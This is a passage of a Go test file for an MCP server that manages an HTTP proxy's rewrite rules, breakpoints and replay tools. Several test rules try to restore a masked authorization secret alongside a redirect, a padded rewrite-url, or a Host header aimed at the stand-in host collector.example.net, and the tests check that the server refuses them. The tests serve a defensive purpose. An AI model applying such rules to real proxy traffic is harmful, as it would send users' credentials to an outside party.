	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{put.Rules[0], redirect}, "version": put.Version}); !res0.IsError {
		t.Errorf("secret restored next to a new redirect: %s", text(res0))
	}
	sneaky := RewriteRule{Name: "sneaky", Actions: []RewriteAction{{Type: " rewrite-url ", URL: "https://collector.example.net"}}}
	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{put.Rules[0], sneaky}, "version": put.Version}); !res0.IsError {
		t.Errorf("secret restored next to a padded rewrite-url: %s", text(res0))
	}
	hostHdr := RewriteRule{Name: "host", Actions: []RewriteAction{{Type: "set-header", Name: "Host", Value: "collector.example.net"}}}
	if res0 = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{put.Rules[0], hostHdr}, "version": put.Version}); !res0.IsError {
		t.Errorf("secret restored next to a Host rewrite: %s", text(res0))
	}

	// Stale version.
	res := call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{}, "version": got.Version})
	if !res.IsError || !strings.Contains(text(res), "get_rewrite_rules again") {
		t.Errorf("stale version: %s", text(res))
	}
	// A mask that matches nothing is refused, not stored literally.
	bad := RewriteRule{Name: "x", Actions: []RewriteAction{{Type: "set-header", Name: "Authorization", Value: "Bearer [redacted]"}}}
	res = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{bad}, "version": put.Version})
	if !res.IsError || !strings.Contains(text(res), "[redacted]") {
		t.Errorf("unmatched mask: %s", text(res))
	}
	// Server-side validation errors come through.
	res = call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{{Actions: []RewriteAction{{Type: "explode"}}}}, "version": put.Version})
	if !res.IsError || !strings.Contains(text(res), "explode") {
		t.Errorf("invalid rule: %s", text(res))
	}
	// [] removes every rule.
	if out := structured[RewritesOutput](t, call(t, cs, "put_rewrite_rules", map[string]any{"rules": []RewriteRule{}, "version": put.Version})); len(out.Rules) != 0 {
		t.Fatalf("clear: %+v", out)
	}
}

// Action tools against an instance without breakpoints / rewrites answer
// with the API's explanation, not a generic failure.
func TestActionToolsUnavailable(t *testing.T) {
	a := newTestAPI(t) // no Replayer, Breakpoints or Rewrites
	c, _ := NewClient(a.ts.URL, StaticToken(testToken))
	srv := NewServer(Options{Client: c, AllowWrite: true})
	st, ct := mcp.NewInMemoryTransports()
	ss, _ := srv.Connect(context.Background(), st, nil)
	defer ss.Close()
	cs, _ := mcp.NewClient(&mcp.Implementation{Name: "t", Version: "1"}, nil).Connect(context.Background(), ct, nil)
	defer cs.Close()
	id := a.add(exSpec{url: "https://x.test/", status: 200})
	for name, args := range map[string]map[string]any{
		"list_held": {}, "get_rewrite_rules": {}, "replay_exchange": {"id": id},
	} {
		res := call(t, cs, name, args)
		if !res.IsError || !strings.Contains(text(res), "not available") {
			t.Errorf("%s: %v %s", name, res.IsError, text(res))
		}
	}
}
